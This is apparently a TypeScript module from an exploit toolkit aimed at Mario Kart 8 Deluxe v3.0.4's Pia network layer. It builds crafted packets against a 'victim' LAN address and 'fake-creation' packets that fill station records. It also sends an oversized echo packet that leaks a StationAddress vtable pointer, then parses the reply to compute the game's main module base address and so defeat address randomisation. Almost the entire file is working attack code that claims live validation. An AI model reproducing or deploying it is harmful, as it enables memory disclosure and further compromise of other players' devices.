/**
 * MK8DX v3.0.4 / Pia 5.9.0 plaintext Pia packet builders and parsers.
 *
 * Pure buffer manipulation only; no sockets or timers in this module.
 * Layouts/offsets follow analysis/agent304A_v304_ts_chain_2026-12-23.md.
 * Live-validated end-to-end on Ryujinx 1.4.0 (fw 23.5.0) on 2026-12-23.
 */

import { TYPE2_MAGIC } from "../../core/constants.ts";
import { checkU64 } from "../../core/check.ts";
import {
  buildPlainType3Packet,
  decryptType2Reply,
  isType2Packet,
  parseProtocolMessage,
  protoHeader,
  type WValues
} from "../../core/wire.ts";
import type { VersionProfile } from "../types.ts";
import { V304_CHAIN, V304_PROFILE } from "./profile.ts";

export interface V304EchoLeak {
  vptr: bigint;
  mainBase: bigint;
}

export interface V304StationAck {
  checksum: number;
}

function buildPlainPiaHeader(): Buffer {
  const header = Buffer.alloc(V304_CHAIN.outerHeaderLen);
  TYPE2_MAGIC.copy(header, 0);
  header[4] = 1;
  return header;
}

/**
 * Wrap a protocol payload in a plaintext Pia type-1 outer header (0x24 bytes).
 * Asserts the raw datagram length never exceeds the Pia Packet validate cap 0x5c0.
 */
export function buildPlainPiaPacket(payload: Buffer): Buffer {
  const rawLen = V304_CHAIN.outerHeaderLen + payload.length;
  if (rawLen > V304_CHAIN.maxRawLen) {
    throw new RangeError(
      `Plaintext Pia packet length 0x${rawLen.toString(16)} exceeds max raw length 0x${V304_CHAIN.maxRawLen.toString(16)}`
    );
  }
  return Buffer.concat([buildPlainPiaHeader(), payload]);
}

/**
 * v3.0.4 LAN type-3 host-message request as a plaintext Pia type-1 packet.
 * Datagram length 0x4c: outer 0x24 + protocol header (flags 0x01, body len 0x10,
 * proto 0x4400) + body 0x10 ([0]=3, [0xc..0xf]=BE32((low16(victimIPv4)<<16)|port)).
 * flags bit2 must stay clear so the accessor preserves the UDP source address;
 * the type-3 reply is sent back to that source StationAddress.
 */
export function buildV304Type3Packet(victimLanIp: string, portCandidate: number): Buffer {
  return buildPlainType3Packet(victimLanIp, portCandidate);
}

/**
 * Unwrap a Pia reply: type-2 AES-GCM (candidate IV IPs in order) or plaintext
 * type-1 (payload starts at outer offset 0x24). Throws on non-Pia/decrypt errors.
 */
export function unwrapPiaReply(packet: Buffer, kPia: Buffer, candidateIps: string[]): Buffer {
  if (isType2Packet(packet)) {
    return decryptType2Reply(packet, kPia, candidateIps).plaintext;
  }
  if (packet.length >= V304_CHAIN.outerHeaderLen && packet.subarray(0, 4).equals(TYPE2_MAGIC) && packet[4] === 1) {
    return Buffer.from(packet.subarray(V304_CHAIN.outerHeaderLen));
  }
  throw new Error("Not a Pia type-1 plaintext or type-2 encrypted reply packet");
}

/**
 * Parse a v3.0.4 LAN type-3 reply plaintext (protocol 0x4400, body[0]==4,
 * body length >= 0x26) into W20/W28/W2c.
 */
export function parseV304Type3ReplyPlaintext(plaintext: Buffer): WValues | null {
  const parsed = parseProtocolMessage(plaintext);
  if (!parsed || parsed.proto !== 0x4400 || parsed.body.length < 0x26) {
    return null;
  }
  if (parsed.body[0] !== 4) {
    return null;
  }
  const body = parsed.body;
  return {
    w20: body.readBigUInt64BE(0x16),
    w28: body.readUInt32BE(0x1e),
    w2c: body.readUInt32BE(0x22)
  };
}

/**
 * v3.0.4 plaintext Pia type-1 StationProtocol 0x1400 fake-creation packet
 * (raw length 0x93, body L=0x57). Unique descriptor fields avoid record
 * collisions between fill creations: sub1 fieldC = 0x1000+index, sub2 fieldC
 * = 0x2000+index (both big-endian u32 at subrecord+0x12).
 */
export function buildV304CreationPacket(w20: bigint, index: number): Buffer {
  if (!Number.isInteger(index) || index < 0) {
    throw new RangeError(`Creation index must be a non-negative integer, got ${index}`);
  }
  const w20Checked = checkU64(w20, "W20");
  const unique1 = 0x1000 + index;
  const unique2 = 0x2000 + index;
  if (unique1 > 0xffffffff || unique2 > 0xffffffff) {
    throw new RangeError(`Creation index ${index} overflows unique descriptor u32 fields`);
  }
  const body = Buffer.alloc(0x57);
  body[0] = 1;
  body[1] = 0;
  body[2] = 8; // required for the StationProtocol type-1 path
  body[3] = 0; // no token check; new-station path
  body.writeBigUInt64BE(w20Checked, 4);
  // body[0x0c..0x10] stay zero; descriptor record starts at body+0x11.
  const descriptorOffset = 0x11;
  const subrecordSize = 0x23;
  const uniqueFieldOffset = 0x12;
  body.writeUInt32BE(unique1, descriptorOffset + uniqueFieldOffset);
  body.writeUInt32BE(unique2, descriptorOffset + subrecordSize + uniqueFieldOffset);
  const payload = Buffer.concat([protoHeader(0x57, 0x1400, { flags: 0x01, key: 0n, token: 0n }), body]);
  return buildPlainPiaPacket(payload);
}

/**
 * v3.0.4 L-5 direct-echo packet (raw 0x5c0) from a fresh source port:
 *  - sub-message #1: proto 0x1400, flags 0x01, o=0, body L1=0x560, body[0]=3
 *  - sub-message #2: proto 0x1400, flags 0x01, o=0x578, body L=0xc,
 *    body = {1,0,8,0, BE64(W20)}
 */
export function buildV304EchoPacket(w20: bigint): Buffer {
  const w20Checked = checkU64(w20, "W20");
  const payload = Buffer.alloc(
    V304_CHAIN.echoTargetBodyOffset + V304_CHAIN.protoHeaderLen + V304_CHAIN.echoTargetBodyLen
  );
  protoHeader(V304_CHAIN.echoPaddingBodyLen, 0x1400, { flags: 0x01, key: 0n, token: 0n }).copy(payload, 0);
  payload[V304_CHAIN.protoHeaderLen] = 3; // harmless StationProtocol type 3 in padding body
  protoHeader(V304_CHAIN.echoTargetBodyLen, 0x1400, { flags: 0x01, key: 0n, token: 0n }).copy(
    payload,
    V304_CHAIN.echoTargetBodyOffset
  );
  const targetBodyOffset = V304_CHAIN.echoTargetBodyOffset + V304_CHAIN.protoHeaderLen;
  payload[targetBodyOffset] = 1;
  payload[targetBodyOffset + 1] = 0;
  payload[targetBodyOffset + 2] = 8;
  payload[targetBodyOffset + 3] = 0;
  payload.writeBigUInt64BE(w20Checked, targetBodyOffset + 4);
  const packet = buildPlainPiaPacket(payload);
  if (packet.length !== V304_CHAIN.echoRawLen) {
    throw new Error(`Internal error: echo packet length 0x${packet.length.toString(16)} != 0x5c0`);
  }
  return packet;
}

/**
 * Parse the v3.0.4 L-5 direct-echo reply plaintext (StationProtocol 0x1400
 * body {2,1,8,0,0,BE64(x3),BE32(w4)}). The leaked 7-byte StationAddress
 * vptr fragment is body[10..16], zero-extended little-endian:
 *   vptr = LE64(body[10..16] || 0x00)
 *   main_base = vptr - profile.stationAddressVptr  (0x12d3560 for v3.0.4)
 */
export function parseV304EchoReplyPlaintext(
  plaintext: Buffer,
  profile: VersionProfile = V304_PROFILE
): V304EchoLeak | null {
  const parsed = parseProtocolMessage(plaintext);
  if (!parsed || parsed.proto !== 0x1400 || parsed.body.length < 0x11) {
    return null;
  }
  const body = parsed.body;
  if (body[0] !== 2 || body[1] !== 1 || body[2] !== 8) {
    return null;
  }
  const raw7 = body.subarray(10, 17);
  const vptrBuf = Buffer.alloc(8);
  raw7.copy(vptrBuf, 0);
  const vptr = vptrBuf.readBigUInt64LE(0);
  const offset = BigInt(profile.offsets.stationAddressVptr);
  const alignMask = BigInt(profile.leak.mainBaseAlignMask);
  if (vptr <= offset) {
    return null;
  }
  if ((vptr & alignMask) !== BigInt(profile.leak.vptrLow12)) {
    return null;
  }
  const mainBase = vptr - offset;
  if (mainBase <= 0n || (mainBase & alignMask) !== 0n) {
    return null;
  }
  return { vptr, mainBase };
}

/** Parse a StationProtocol type-5 ACK plaintext: proto 0x1400, body {5,0,0,0,BE32(checksum)}. */
export function parseStationAckPlaintext(plaintext: Buffer): V304StationAck | null {
  const parsed = parseProtocolMessage(plaintext);
  if (!parsed || parsed.proto !== 0x1400 || parsed.body.length < 8 || parsed.body[0] !== 5) {
    return null;
  }
  return { checksum: parsed.body.readUInt32BE(4) };
}
